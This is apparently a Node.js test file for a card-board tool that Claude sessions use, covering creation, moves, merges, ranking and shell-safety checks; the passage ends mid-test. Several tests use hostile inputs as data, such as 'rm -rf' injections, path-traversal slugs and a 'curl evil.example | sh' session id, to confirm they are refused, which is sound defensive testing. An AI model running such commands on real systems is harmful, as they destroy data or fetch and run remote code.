// Usage: npm test. The core every write goes through (lib/cards.mjs): the server's buttons and the
// `zenboard` command Claude sessions use. Each test gets its own temp board and a fixed day.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';
import { openBoard } from '../lib/cards.mjs';
import { BASIC, buildHtml, columns, makeBoard, writeCard } from './fixture.mjs';

const TODAY = '2026-11-14';
const fresh = (spec = {}) => {
  const root = makeBoard(spec);
  return { root, board: openBoard(root, { today: () => TODAY }) };
};
const file = (root, slug) => readFileSync(path.join(root, 'cards', `${slug}.md`), 'utf8');
const front = (root, slug) => yaml.load(file(root, slug).split('---\n')[1], { schema: yaml.JSON_SCHEMA });
const SESSION = 'b44181ea-7803-4c1f-a6d1-f09092058219';

test('create: a title becomes a slug, the card starts as an idea dated today', () => {
  const { root, board } = fresh();
  assert.equal(board.create('Señal: a new  Idea!'), 'senal-a-new-idea');
  assert.deepEqual(front(root, 'senal-a-new-idea'), { title: 'Señal: a new  Idea!', status: 'idea', created: TODAY, label: 'other' });
});

test('create: a taken slug gets -2, then -3', () => {
  const { board } = fresh();
  assert.equal(board.create('Same'), 'same');
  assert.equal(board.create('Same'), 'same-2');
  assert.equal(board.create('same!'), 'same-3');
});

test('create: an empty title or one with no letters is refused', () => {
  const { board } = fresh();
  assert.throws(() => board.create('   '), /title/i);
  assert.throws(() => board.create('!!!'), /title/i);
});

test('create: a body, a status and what it waits on can be given at once', () => {
  const { root, board } = fresh();
  const slug = board.create('Clutch profile', { body: 'See plans/x.md.\n', status: 'waiting', waiting: 'Gabe signs up', after: '2026-12-04' });
  assert.deepEqual(front(root, slug), { title: 'Clutch profile', status: 'waiting', created: TODAY, label: 'marketing', waiting: 'Gabe signs up', after: '2026-12-04' });
  assert.match(file(root, slug), /---\nSee plans\/x\.md\.\n$/);
  assert.throws(() => board.create('No reason', { status: 'waiting' }), /waiting on/i);
  assert.throws(() => board.create('Bad status', { status: 'someday' }), /status/i);
});

test('roundtrip: a hand-edited card keeps its body byte for byte and every key, and dates stay strings', () => {
  const { root, board } = fresh();
  const body = '# Notes\n\nA line with: colons, "quotes" and a {setup_price} token.\n\n- [ ] item\n';
  writeFileSync(path.join(root, 'cards', 'hand.md'), `---\ntitle: "Hand: edited"\nstatus: idea\ncreated: 2026-11-01\nowner: gabe\n---\n${body}`);
  board.move('hand', 'next');
  const f = front(root, 'hand');
  assert.equal(f.owner, 'gabe');
  assert.equal(f.created, '2026-11-01');
  assert.equal(typeof f.created, 'string');
  assert.equal(file(root, 'hand').split('---\n').slice(2).join('---\n'), body);
});

test('move: only the moves the column lists in flow.yaml', () => {
  const { root, board } = fresh(BASIC);
  board.move('i-new', 'next');
  assert.equal(front(root, 'i-new').status, 'next');
  assert.throws(() => board.move('i-old', 'done'), /can't move/i);
  assert.throws(() => board.move('i-old', 'nowhere'), /can't move/i);
  assert.throws(() => board.move('missing', 'next'), /no card/i);
});

test('move: Doing has no cap, and every move records when it happened', () => {
  const { root, board } = fresh(BASIC);
  board.move('n-one', 'doing');
  board.move('n-two', 'doing');
  assert.equal(front(root, 'n-two').status, 'doing');
  assert.match(front(root, 'n-two').moved, /^\d{4}-\d{2}-\d{2}T/);
});

test('move: done stamps the day, reopening clears it', () => {
  const { root, board } = fresh(BASIC);
  board.move('d-a', 'done');
  assert.equal(front(root, 'd-a').done, TODAY);
  board.move('d-a', 'doing');
  assert.equal(front(root, 'd-a').done, undefined);
});

test('move: Waiting needs what it waits on, and leaving it clears that and the date', () => {
  const { root, board } = fresh(BASIC);
  assert.throws(() => board.move('d-a', 'waiting'), /waiting on/i);
  assert.throws(() => board.move('d-a', 'waiting', { waiting: 'x', after: 'soon' }), /date/i);
  board.move('d-a', 'waiting', { waiting: 'the client', after: '2026-12-01' });
  assert.equal(front(root, 'd-a').waiting, 'the client');
  board.move('d-a', 'doing');
  assert.equal(front(root, 'd-a').waiting, undefined);
  assert.equal(front(root, 'd-a').after, undefined);
});

test('attach: adds the session once and moves the card to Doing', () => {
  const { root, board } = fresh(BASIC);
  board.attach('n-one', SESSION, 'built step 1');
  board.attach('n-one', SESSION, 'again');
  const f = front(root, 'n-one');
  assert.equal(f.status, 'doing');
  assert.deepEqual(f.sessions, [{ id: SESSION, date: TODAY, note: 'built step 1' }]);
});

test('attach: a session id must look like one', () => {
  const { board } = fresh(BASIC);
  assert.throws(() => board.attach('d-a', ''), /session/i);
  assert.throws(() => board.attach('d-a', 'not a uuid; rm -rf'), /session/i);
});

test('handoff: appends a dated section, and a second one that day is numbered', () => {
  const { root, board } = fresh(BASIC);
  board.handoff('i-ranked-1', 'Next: build step 2.\n');
  board.handoff('i-ranked-1', 'Next: build step 3.');
  const text = file(root, 'i-ranked-1');
  assert.match(text, /The first idea\.\n\n## Handoff 2026-11-14\n\nNext: build step 2\.\n\n## Handoff 2026-11-14 \(2\)\n\nNext: build step 3\.\n$/);
  assert.throws(() => board.handoff('i-ranked-1', '  '), /empty/i);
});

test('rank: keeps known open slugs once, drops the rest, and writes ranking.yaml with the ONE THING', () => {
  const { root, board } = fresh(BASIC);
  board.rank({
    order: [{ slug: 'n-one', why: 'a' }, { slug: 'nope', why: 'b' }, { slug: 'n-one', why: 'c' }, { slug: 'done-01', why: 'd' }, { slug: 'd-a', why: 'e' }],
    next: 'd-a',
    drop: [{ slug: 'i-old', why: 'f' }, { slug: 'nope', why: 'g' }],
  });
  const r = yaml.load(readFileSync(path.join(root, 'data', 'ranking.yaml'), 'utf8'), { schema: yaml.JSON_SCHEMA });
  assert.deepEqual(r, {
    date: TODAY, one_thing: 'Land 3 Claude setup clients', next: 'd-a',
    order: [{ slug: 'n-one', why: 'a' }, { slug: 'd-a', why: 'e' }], drop: [{ slug: 'i-old', why: 'f' }],
  });
});

test('rank: a next outside the order falls back to the first, JSON text is read, junk is refused', () => {
  const { root, board } = fresh(BASIC);
  board.rank(JSON.stringify({ order: [{ slug: 'n-two', why: 'a' }], next: 'zzz' }));
  assert.equal(yaml.load(readFileSync(path.join(root, 'data', 'ranking.yaml'), 'utf8')).next, 'n-two');
  assert.throws(() => board.rank('not json'), /ranking/i);
  assert.throws(() => board.rank({ order: [{ slug: 'zzz', why: 'a' }], next: 'zzz' }), /ranking/i);
});

test('brief: the ONE THING and every open card, nothing closed, long notes cut', () => {
  const { root, board } = fresh(BASIC);
  writeCard(root, { slug: 'long', title: 'Long', status: 'idea', created: TODAY, body: 'word '.repeat(500) });
  const brief = board.brief();
  assert.match(brief, /ONE THING: Land 3 Claude setup clients/);
  for (const slug of ['i-new', 'n-two', 'd-a', 'w-past', 'long']) assert.match(brief, new RegExp(`slug: ${slug}\\b`));
  assert.doesNotMatch(brief, /done-0|x-dropped/);
  assert.match(brief, /sessions: 2/);
  assert.ok(brief.length < 3000, brief.length);
});

test('one thing: trimmed, dated, never empty', () => {
  const { root, board } = fresh();
  board.setOneThing('  Land 3 clients  ');
  const saved = yaml.load(readFileSync(path.join(root, 'data', 'one-thing.yaml'), 'utf8'), { schema: yaml.JSON_SCHEMA });
  assert.deepEqual(saved, { text: 'Land 3 clients', set: TODAY });
  assert.throws(() => board.setOneThing(' '), /empty/i);
});

test('safety: a slug can never reach outside cards/', () => {
  const { root, board } = fresh(BASIC);
  for (const slug of ['../CLAUDE', 'a/b', '..', '', 'UPPER', 'x.md']) {
    assert.throws(() => board.move(slug, 'next'), /no card|slug/i, slug);
    assert.throws(() => board.handoff(slug, 'x'), /no card|slug/i, slug);
  }
  assert.ok(!existsSync(path.join(root, 'CLAUDE.md')));
});

test('check: a clean board has no problems; each bad card is named', () => {
  const { root, board } = fresh(BASIC);
  assert.deepEqual(board.check(), []);
  writeFileSync(path.join(root, 'cards', 'bad-status.md'), '---\ntitle: X\nstatus: someday\ncreated: 2026-11-01\n---\n');
  writeFileSync(path.join(root, 'cards', 'no-front.md'), 'just text\n');
  writeFileSync(path.join(root, 'cards', 'bad-yaml.md'), '---\ntitle: [unclosed\n---\n');
  writeCard(root, { slug: 'wait-no-reason', title: 'W', status: 'waiting', created: TODAY });
  writeFileSync(path.join(root, 'cards', 'Bad Name.md'), '---\ntitle: X\nstatus: idea\ncreated: 2026-11-01\n---\n');
  const problems = board.check();
  for (const f of ['bad-status', 'no-front', 'bad-yaml', 'wait-no-reason', 'Bad Name']) {
    assert.ok(problems.some((p) => p.file === `${f}.md`), `${f}: ${JSON.stringify(problems)}`);
  }
});

test('shortcodes in notes are escaped on the way in, and check flags an unescaped one (review C2)', () => {
  const { root, board } = fresh(BASIC);
  const slug = board.create('Quote', { body: 'Use {{< chart "x" >}} and {{% note %}}.\n' });
  board.handoff(slug, 'Then {{< graphic >}}.');
  assert.match(file(root, slug), /\{\{<\/\* chart "x" \*\/>\}\} and \{\{%\/\* note \*\/%\}\}/);
  assert.match(file(root, slug), /\{\{<\/\* graphic \*\/>\}\}/);
  board.handoff(slug, 'Already escaped {{</* x */>}}.');
  assert.match(file(root, slug), /Already escaped \{\{<\/\* x \*\/>\}\}\./);
  assert.deepEqual(board.check(), []);
  writeCard(root, { slug: 'raw', title: 'Raw', status: 'idea', created: TODAY, body: 'Hand note {{< chart >}}\n' });
  assert.ok(board.check().some((p) => p.file === 'raw.md' && /shortcode/.test(p.problem)));
});

test('dates must be real calendar days (review C3)', () => {
  const { root, board } = fresh(BASIC);
  assert.throws(() => board.move('d-a', 'waiting', { waiting: 'x', after: '2026-02-30' }), /date/i);
  assert.throws(() => board.create('X', { status: 'waiting', waiting: 'x', after: '2026-13-01' }), /date/i);
  board.move('d-a', 'waiting', { waiting: 'x', after: '2028-02-29' });
  writeCard(root, { slug: 'bad-day', title: 'B', status: 'idea', created: '2026-11-31' });
  assert.ok(board.check().some((p) => p.file === 'bad-day.md'));
});

test('rank stores the ONE THING it was given, not the one on disk now (review C4)', () => {
  const { root, board } = fresh(BASIC);
  board.setOneThing('Changed meanwhile');
  board.rank({ order: [{ slug: 'n-one', why: 'a' }], next: 'n-one', drop: [] }, 'Land 3 Claude setup clients');
  assert.match(readFileSync(path.join(root, 'data', 'ranking.yaml'), 'utf8'), /one_thing: Land 3 Claude setup clients/);
});

test('labels: a new card is labeled from its title by data/labels.yaml, most words wins, then the first, accents and case aside', () => {
  const { root, board } = fresh();
  const labelOf = (title) => front(root, board.create(title)).label;
  assert.equal(labelOf('LinkedIn slides for the free offer'), 'marketing', 'two marketing words to one offers word');
  assert.equal(labelOf('LinkedIn pricing'), 'marketing', 'one word each: marketing comes before offers');
  assert.equal(labelOf('LinkedIn pricing and payment'), 'offers', 'two offers words beat one marketing word, though marketing comes first');
  assert.equal(labelOf('Pricing price'), 'offers', 'a word counts once per label, "price" also starts "pricing"');
  assert.equal(board.labelFor('the blog post and the backlink'), 'content', 'the board labels any text, as the tools page does');
  assert.equal(labelOf('Make a payment link'), 'offers');
  assert.equal(labelOf('Backlink strategies from YouTube video'), 'content');
  assert.equal(labelOf('Feedback de DISEÑO del CTA'), 'design');
  assert.equal(labelOf('Accent font usage guidelines'), 'design', '"guide" starts a word, it doesn\'t hide inside one');
  assert.equal(labelOf('Repost the thing'), 'other', '"post" must start a word');
  assert.equal(labelOf('Enlace de Wallapop'), 'other');
});

test('labels: set one by hand, refuse an unknown one, and fill in cards that have none', () => {
  const { root, board } = fresh(BASIC);
  board.label('i-new', 'tooling');
  assert.equal(front(root, 'i-new').label, 'tooling');
  assert.throws(() => board.label('i-new', 'nope'), /label/i);
  assert.equal(board.relabel(), BASIC.cards.length - 1, 'every card but the hand-labeled one');
  assert.equal(front(root, 'i-new').label, 'tooling', 'relabel keeps a label already set');
  assert.equal(board.relabel(), 0);
  writeCard(root, { slug: 'odd', title: 'Odd', status: 'idea', created: TODAY, label: 'nope' });
  assert.ok(board.check().some((p) => p.file === 'odd.md' && /label/.test(p.problem)));
});

test('merge: the target takes every session and every note, the others are hidden and point to it', () => {
  const { root, board } = fresh(BASIC);
  writeCard(root, { slug: 'more', title: 'More of A', status: 'idea', created: TODAY, sessions: [{ id: SESSION, date: TODAY }, { id: '11111111-aaaa-4aaa-8aaa-111111111111', date: '2026-11-06' }], body: 'Its own notes.\n' });
  board.merge('d-a', ['more', 'i-ranked-1'], { title: 'Doing A, all of it' });
  const target = front(root, 'd-a');
  assert.equal(target.title, 'Doing A, all of it');
  assert.equal(target.status, 'doing', 'the target keeps its column');
  assert.deepEqual(target.sessions.map((s) => s.id), ['11111111-aaaa-4aaa-8aaa-111111111111', '22222222-bbbb-4bbb-8bbb-222222222222', SESSION], 'every session once, oldest first');
  const body = file(root, 'd-a');
  assert.match(body, /## Merged: More of A\n\nIts own notes\./);
  assert.match(body, /## Merged: Ranked idea one\n\nThe first idea\./);
  for (const slug of ['more', 'i-ranked-1']) {
    assert.equal(front(root, slug).status, 'merged');
    assert.equal(front(root, slug).merged_into, 'd-a');
    assert.equal(front(root, slug).sessions, undefined, 'its sessions now live on the target');
  }
  assert.deepEqual(board.check(), []);
});

test('merge: refuses nothing to merge, a card into itself, an unknown or already merged card', () => {
  const { board } = fresh(BASIC);
  assert.throws(() => board.merge('d-a', []), /at least one/i);
  assert.throws(() => board.merge('d-a', ['d-a']), /itself/i);
  assert.throws(() => board.merge('d-a', ['nope']), /no card/i);
  board.merge('d-a', ['i-new']);
  assert.throws(() => board.merge('d-b', ['i-new']), /already merged/i);
  assert.throws(() => board.merge('i-new', ['d-b']), /already merged/i);
});

test('merge: a session on a merged card is pointed to the card it went into', () => {
  const { board } = fresh(BASIC);
  board.merge('d-a', ['i-new']);
  assert.throws(() => board.attach('i-new', SESSION), /merged into "d-a"/);
});

test('consolidate: one column at a time; groups keep at least two of its cards, each card in one group only', () => {
  const { root, board } = fresh(BASIC);
  board.suggestMerges({ groups: [
    { title: 'Ideas, together', target: 'i-ranked-1', slugs: ['i-ranked-1', 'i-ranked-2', 'nope'], why: 'Same work' },
    { title: 'Reuses a card', target: 'zzz', slugs: ['i-ranked-2', 'i-new', 'i-old'], why: 'b' },
    { title: 'Crosses a column', target: 'i-new', slugs: ['i-new', 'n-one'], why: 'Next is another column' },
  ] }, 'idea');
  board.suggestMerges({ groups: [{ title: 'Old work', target: 'done-01', slugs: ['done-01', 'done-02'], why: 'Same' }] }, 'done');
  const saved = yaml.load(readFileSync(path.join(root, 'data', 'merges.yaml'), 'utf8'), { schema: yaml.JSON_SCHEMA });
  assert.deepEqual(saved.groups, [
    { column: 'idea', title: 'Ideas, together', target: 'i-ranked-1', slugs: ['i-ranked-1', 'i-ranked-2'], why: 'Same work' },
    { column: 'idea', title: 'Reuses a card', target: 'i-new', slugs: ['i-new', 'i-old'], why: 'b' },
    { column: 'done', title: 'Old work', target: 'done-01', slugs: ['done-01', 'done-02'], why: 'Same' },
  ], 'a column\'s new suggestions replace only its own');
  board.suggestMerges({ groups: [] }, 'idea');
  assert.deepEqual(yaml.load(readFileSync(path.join(root, 'data', 'merges.yaml'), 'utf8')).groups.map((g) => g.column), ['done']);
  assert.throws(() => board.suggestMerges('not json', 'idea'), /suggestion/i);
  assert.throws(() => board.suggestMerges({ groups: [] }, 'dropped'), /column/i);
});

test('consolidate: the brief for one column holds only its cards', () => {
  const { board } = fresh(BASIC);
  const brief = board.brief('waiting');
  assert.match(brief, /slug: w-past/);
  assert.doesNotMatch(brief, /slug: (i-|n-|d-)/);
  assert.match(board.brief('done'), /slug: done-01/);
});

test('consolidate: accepting a group merges it under its title and drops it; dismissing just drops it', () => {
  const { root, board } = fresh(BASIC);
  board.suggestMerges({ groups: [
    { title: 'All the ideas', target: 'i-ranked-1', slugs: ['i-ranked-1', 'i-ranked-2'], why: 'a' },
    { title: 'Old and new', target: 'i-new', slugs: ['i-new', 'i-old'], why: 'b' },
  ] }, 'idea');
  board.acceptMerge('i-ranked-1');
  assert.equal(front(root, 'i-ranked-1').title, 'All the ideas');
  assert.equal(front(root, 'i-ranked-2').status, 'merged');
  board.dismissMerge('i-new');
  assert.equal(front(root, 'i-old').status, 'idea');
  assert.deepEqual(yaml.load(readFileSync(path.join(root, 'data', 'merges.yaml'), 'utf8')).groups, []);
  assert.throws(() => board.acceptMerge('nope'), /no suggestion/i);
});

test('restore: a dropped card goes back to the column it was dropped from', () => {
  const { root, board } = fresh(BASIC);
  board.move('n-one', 'dropped');
  assert.equal(front(root, 'n-one').was, 'next');
  board.restore('n-one');
  assert.equal(front(root, 'n-one').status, 'next');
  assert.equal(front(root, 'n-one').was, undefined);
  assert.throws(() => board.restore('n-one'), /isn't hidden/);
});

test('restore: a merged card takes back its sessions and column, and its notes leave the target', () => {
  const { root, board } = fresh(BASIC);
  const before = file(root, 'd-b');
  writeCard(root, { slug: 'side', title: 'Side work', status: 'waiting', created: TODAY, waiting: 'x', sessions: [{ id: SESSION, date: TODAY }], body: 'Side notes.\n' });
  board.merge('d-b', ['side']);
  assert.match(file(root, 'd-b'), /Merged: Side work/);
  board.restore('side');
  const side = front(root, 'side');
  assert.equal(side.status, 'waiting');
  assert.deepEqual(side.sessions.map((s) => s.id), [SESSION]);
  assert.equal(side.merged_into, undefined);
  assert.equal(file(root, 'd-b').replace(/\nsessions:\n(?: {2}- .*\n|\s{4}.*\n)*/, '\n'), before.replace(/\nsessions:\n(?: {2}- .*\n|\s{4}.*\n)*/, '\n'), 'the target is as it was, notes and all');
  assert.equal(front(root, 'd-b').sessions, undefined);
  assert.deepEqual(board.check(), []);
});

test('snapshot and put back: files return byte for byte, cards and data alike', () => {
  const { root, board } = fresh(BASIC);
  const snap = board.snapshot({ cards: ['d-a', 'i-new'], data: ['ranking'] });
  const before = [file(root, 'd-a'), file(root, 'i-new'), readFileSync(path.join(root, 'data', 'ranking.yaml'), 'utf8')];
  board.merge('d-a', ['i-new']);
  board.rank({ order: [{ slug: 'n-one', why: 'x' }], next: 'n-one', drop: [] });
  board.putBack(snap);
  assert.deepEqual([file(root, 'd-a'), file(root, 'i-new'), readFileSync(path.join(root, 'data', 'ranking.yaml'), 'utf8')], before);
});

test('open: a card resumes its latest session, or starts one with /card; only checked ids and slugs reach the shell', () => {
  const { board } = fresh(BASIC);
  assert.equal(board.openCommand('d-a'), 'claude --resume 22222222-bbbb-4bbb-8bbb-222222222222');
  assert.equal(board.openCommand('d-a', '11111111-aaaa-4aaa-8aaa-111111111111'), 'claude --resume 11111111-aaaa-4aaa-8aaa-111111111111');
  assert.equal(board.openCommand('i-new'), 'claude "/card i-new"');
  assert.throws(() => board.openCommand('d-a', '99999999-aaaa-4aaa-8aaa-999999999999'), /isn't on/);
  assert.throws(() => board.openCommand('d-a', '$(rm -rf ~)'), /isn't on/);
  assert.throws(() => board.openCommand('../x'), /slug/);
  assert.equal(board.openCommand('d-a', undefined, { fresh: true }), 'claude "/card d-a"', 'fresh starts a new session even on a card that has some');
  assert.throws(() => board.openCommand('../x', undefined, { fresh: true }), /slug/);
});

// --- Gaps the mutation sweep found (2026-11-14): each test below fails when one line of the core is broken ---------

test('check names each frontmatter problem in words, and a card with no title or a list for frontmatter is flagged', () => {
  const { root, board } = fresh();
  writeFileSync(path.join(root, 'cards', 'no-front.md'), 'just text\n');
  writeFileSync(path.join(root, 'cards', 'bad-yaml.md'), '---\ntitle: [unclosed\n---\n');
  writeFileSync(path.join(root, 'cards', 'a-list.md'), '---\n- one\n- two\n---\n');
  writeFileSync(path.join(root, 'cards', 'untitled.md'), '---\nstatus: idea\ncreated: 2026-11-01\n---\n');
  const said = Object.fromEntries(board.check().map((p) => [p.file, p.problem]));
  assert.match(said['no-front.md'], /has no frontmatter/);
  assert.match(said['bad-yaml.md'], /isn't valid YAML/);
  assert.match(said['a-list.md'], /isn't a set of keys/);
  assert.match(said['untitled.md'], /needs a title/);
});

test('list skips files that aren\'t cards', () => {
  const { root, board } = fresh(BASIC);
  writeFileSync(path.join(root, 'cards', 'Not A Slug.md'), '---\ntitle: X\nstatus: idea\ncreated: 2026-11-01\n---\n');
  writeFileSync(path.join(root, 'cards', 'notes.txt'), 'x');
  assert.ok(!board.list().some((c) => c.slug === 'Not A Slug' || c.slug.startsWith('notes')));
  assert.equal(board.list().length, BASIC.cards.length);
});

test('create refuses sessions without a real id or date, and stamps done only on a Done card', () => {
  const { root, board } = fresh();
  assert.throws(() => board.create('X', { sessions: [{ id: 'nope', date: TODAY }] }), /session id/);
  assert.throws(() => board.create('Y', { sessions: [{ id: SESSION, date: 'soon' }] }), /session id/);
  const idea = board.create('An idea', { status: 'idea', done: '2026-11-01' });
  assert.equal(front(root, idea).done, undefined, 'an idea has no done date, whatever it was given');
  const finished = board.create('Finished', { status: 'done', done: '2026-11-01' });
  assert.equal(front(root, finished).done, '2026-11-01');
});

test('restore puts a card whose old column is unknown back in Ideas', () => {
  const { root, board } = fresh();
  writeCard(root, { slug: 'lost', title: 'Lost', status: 'dropped', created: TODAY, was: 'someday' });
  writeCard(root, { slug: 'old', title: 'Old', status: 'dropped', created: TODAY });
  board.restore('lost');
  board.restore('old');
  assert.equal(front(root, 'lost').status, 'idea');
  assert.equal(front(root, 'old').status, 'idea');
});

test('rank says plainly when the answer isn\'t JSON; dismissing a suggestion that isn\'t there is refused', () => {
  const { board } = fresh(BASIC);
  assert.throws(() => board.rank('{oops'), /isn't JSON/);
  assert.throws(() => board.dismissMerge('i-new'), /no suggestion for "i-new"/);
  assert.throws(() => board.suggestMerges('{oops', 'idea'), /aren't JSON/);
});

// --- Gaps the independent test review found (2026-11-14): fixtures that passed by accident, rules never reached ------

test('merge lists sessions oldest first even when the cards list them out of order', () => {
  const { root, board } = fresh(BASIC);
  writeCard(root, { slug: 'late', title: 'Late', status: 'idea', created: TODAY, sessions: [{ id: SESSION, date: '2026-11-08' }, { id: '33333333-cccc-4ccc-8ccc-333333333333', date: '2026-11-01' }] });
  board.merge('d-a', ['late']);
  assert.deepEqual(front(root, 'd-a').sessions.map((s) => s.date), ['2026-11-01', '2026-11-06', '2026-11-07', '2026-11-08']);
});

test('open resumes the newest session even when it isn\'t listed last', () => {
  const { root, board } = fresh();
  writeCard(root, { slug: 'x', title: 'X', status: 'doing', created: TODAY, sessions: [{ id: SESSION, date: '2026-11-10' }, { id: '33333333-cccc-4ccc-8ccc-333333333333', date: '2026-11-02' }] });
  assert.equal(board.openCommand('x'), `claude --resume ${SESSION}`);
});

test('restore gives back only the merged card\'s sessions; the target keeps its own', () => {
  const { root, board } = fresh(BASIC);
  writeCard(root, { slug: 'side', title: 'Side', status: 'idea', created: TODAY, sessions: [{ id: SESSION, date: TODAY }] });
  board.merge('d-a', ['side']);
  board.restore('side');
  assert.deepEqual(front(root, 'd-a').sessions.map((s) => s.id), ['11111111-aaaa-4aaa-8aaa-111111111111', '22222222-bbbb-4bbb-8bbb-222222222222']);
  assert.deepEqual(front(root, 'side').sessions.map((s) => s.id), [SESSION]);
});

test('accepting a suggestion drops every other suggestion that shared one of its cards', () => {
  const { root, board } = fresh(BASIC);
  writeFileSync(path.join(root, 'data', 'merges.yaml'), yaml.dump({ date: TODAY, groups: [
    { column: 'idea', title: 'A', target: 'i-new', slugs: ['i-new', 'i-old'], why: 'a' },
    { column: 'idea', title: 'B', target: 'i-ranked-1', slugs: ['i-ranked-1', 'i-new'], why: 'b' },
    { column: 'next', title: 'C', target: 'n-one', slugs: ['n-one', 'n-two'], why: 'c' },
  ] }));
  board.acceptMerge('i-new');
  assert.deepEqual(yaml.load(readFileSync(path.join(root, 'data', 'merges.yaml'), 'utf8')).groups.map((g) => g.title), ['C']);
});

test('relabel gives an unlabeled card the label its title matches', () => {
  const { root, board } = fresh();
  writeCard(root, { slug: 'post', title: 'LinkedIn post about pricing', status: 'idea', created: TODAY });
  writeCard(root, { slug: 'misc', title: 'Wallapop link', status: 'idea', created: TODAY });
  board.relabel();
  assert.equal(front(root, 'post').label, 'marketing');
  assert.equal(front(root, 'misc').label, 'other');
});

test('check says what is wrong with each bad card', () => {
  const { root, board } = fresh(BASIC);
  writeFileSync(path.join(root, 'cards', 'bad-status.md'), '---\ntitle: X\nstatus: someday\ncreated: 2026-11-01\n---\n');
  writeCard(root, { slug: 'wait-no-reason', title: 'W', status: 'waiting', created: TODAY });
  writeCard(root, { slug: 'bad-session', title: 'S', status: 'idea', created: TODAY, sessions: [{ id: 'nope', date: TODAY }] });
  writeCard(root, { slug: 'orphan', title: 'O', status: 'merged', created: TODAY, merged_into: 'gone' });
  const said = Object.fromEntries(board.check().map((p) => [p.file, p.problem]));
  assert.match(said['bad-status.md'], /status "someday" isn't one of/);
  assert.match(said['wait-no-reason.md'], /needs `waiting:`/);
  assert.match(said['bad-session.md'], /each session needs an id/);
  assert.match(said['orphan.md'], /merged_into "gone" isn't a card/);
});

test('writes leave no temp file behind', () => {
  const { root, board } = fresh(BASIC);
  board.create('One');
  board.move('one', 'next');
  board.rank({ order: [{ slug: 'one', why: 'x' }], next: 'one', drop: [] });
  assert.deepEqual(readdirSync(path.join(root, '.build', 'tmp')), []);
});

test('attach: a second /card in one session leaves the first card alone; only a card the sync made is folded in (audit B1)', () => {
  const { root, board } = fresh(BASIC);
  board.attach('n-one', SESSION);
  board.attach('n-two', SESSION);
  assert.equal(front(root, 'n-one').status, 'doing');
  assert.deepEqual(front(root, 'n-one').sessions.map((s) => s.id), [SESSION]);
  assert.equal(front(root, 'n-two').status, 'doing');
});

test('restore: a session the target already held stays on the target (audit B6)', () => {
  const { root, board } = fresh();
  writeCard(root, { slug: 'auto', title: 'Auto', status: 'doing', created: TODAY, sessions: [{ id: SESSION, date: TODAY }] });
  writeCard(root, { slug: 'target', title: 'Target', status: 'doing', created: TODAY, sessions: [{ id: SESSION, date: TODAY }] });
  board.merge('target', ['auto']);
  board.restore('auto');
  assert.deepEqual(front(root, 'target').sessions.map((s) => s.id), [SESSION]);
  assert.equal(board.which(SESSION), 'target');
  assert.deepEqual(board.check(), []);
});

test('restore: the first card of a merge chain takes its session and notes back from the card at the end (audit B5)', () => {
  const { root, board } = fresh();
  const [A, B] = ['aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa', 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb'];
  writeCard(root, { slug: 'x', title: 'X', status: 'idea', created: TODAY, sessions: [{ id: A, date: TODAY }], body: 'X notes.\n' });
  writeCard(root, { slug: 'y', title: 'Y', status: 'idea', created: TODAY, sessions: [{ id: B, date: TODAY }], body: 'Y notes.\n' });
  writeCard(root, { slug: 'z', title: 'Z', status: 'idea', created: TODAY, body: 'Z notes.\n' });
  board.merge('y', ['x']);
  board.merge('z', ['y']);
  board.restore('x');
  assert.deepEqual(front(root, 'x').sessions.map((s) => s.id), [A]);
  assert.deepEqual(front(root, 'z').sessions.map((s) => s.id), [B]);
  assert.doesNotMatch(file(root, 'z'), /X notes/);
  board.restore('y');
  assert.deepEqual(front(root, 'y').sessions.map((s) => s.id), [B]);
  assert.equal(front(root, 'z').sessions, undefined);
  assert.doesNotMatch(file(root, 'z'), /Merged/);
  assert.deepEqual(board.check(), []);
});

test('a suggestion is found by the card it keeps: a page from before a change merges what it showed or nothing (audit B3)', () => {
  const { root, board } = fresh(BASIC);
  const suggest = (groups) => writeFileSync(path.join(root, 'data', 'merges.yaml'), yaml.dump({ date: TODAY, groups }));
  suggest([
    { column: 'idea', title: 'A', target: 'i-new', slugs: ['i-new', 'i-old'], why: 'a' },
    { column: 'next', title: 'C', target: 'n-one', slugs: ['n-one', 'n-two'], why: 'c' },
  ]);
  board.dismissMerge('i-new');
  board.acceptMerge('n-one', ['n-one', 'n-two']);
  assert.equal(front(root, 'n-two').status, 'merged');
  assert.equal(front(root, 'i-old').status, 'idea');
  suggest([{ column: 'idea', title: 'R', target: 'i-ranked-1', slugs: ['i-ranked-1', 'i-ranked-2'], why: 'r' }]);
  assert.throws(() => board.acceptMerge('i-ranked-1', ['i-ranked-1', 'i-new']), /changed/);
  board.move('i-ranked-2', 'next');
  assert.throws(() => board.acceptMerge('i-ranked-1', ['i-ranked-1', 'i-ranked-2']), /isn't in Ideas/);
  assert.equal(front(root, 'i-ranked-2').status, 'next');
});

test('Doing has a Drop key like the other open columns, and Restore puts the card back in Doing (the card skill\'s "drop it")', () => {
  const { root, board } = fresh(BASIC);
  board.move('d-a', 'dropped');
  assert.equal(front(root, 'd-a').status, 'dropped');
  board.restore('d-a');
  assert.equal(front(root, 'd-a').status, 'doing');
});

// --- Gaps the second mutation sweep found (2026-12-07) ------------------------------------------------------------

test('a card file never holds YAML anchors or aliases, even when one object is written twice', () => {
  const { root, board } = fresh();
  // The same session object twice: a YAML writer left to itself writes &ref_0 then *ref_0, which Hugo and a person
  // reading the card would both stumble on
  const s = { id: SESSION, date: TODAY };
  const slug = board.create('Twice', { sessions: [s, s] });
  assert.doesNotMatch(file(root, slug), /[&*]ref/);
  assert.deepEqual(front(root, slug).sessions, [s, s]);
});

test('brief: a note exactly as long as the cut is given whole, with no ellipsis', () => {
  const { root, board } = fresh();
  const note = 'x'.repeat(300); // BRIEF_NOTES in lib/cards.mjs
  writeCard(root, { slug: 'exact', title: 'Exact', status: 'idea', created: TODAY, body: `${note}\n` });
  assert.match(board.brief(), new RegExp(`notes: ${note}$`, 'm'));
  writeCard(root, { slug: 'exact', title: 'Exact', status: 'idea', created: TODAY, body: `${note}y\n` });
  assert.match(board.brief(), new RegExp(`notes: ${note}…$`, 'm'), 'one more character is cut');
});

// --- Gaps the pre-release security review found (2026-12-07) -------------------------------------------------------

test('Open never runs a session id a card file made up: only real Claude session ids reach the command', () => {
  const root = makeBoard({ cards: [] });
  const SHELL = 'x; curl evil.example | sh';
  writeCard(root, { slug: 'hostile', title: 'Hostile', status: 'doing', created: '2026-11-01', sessions: [{ id: SHELL, date: '2026-12-01' }] });
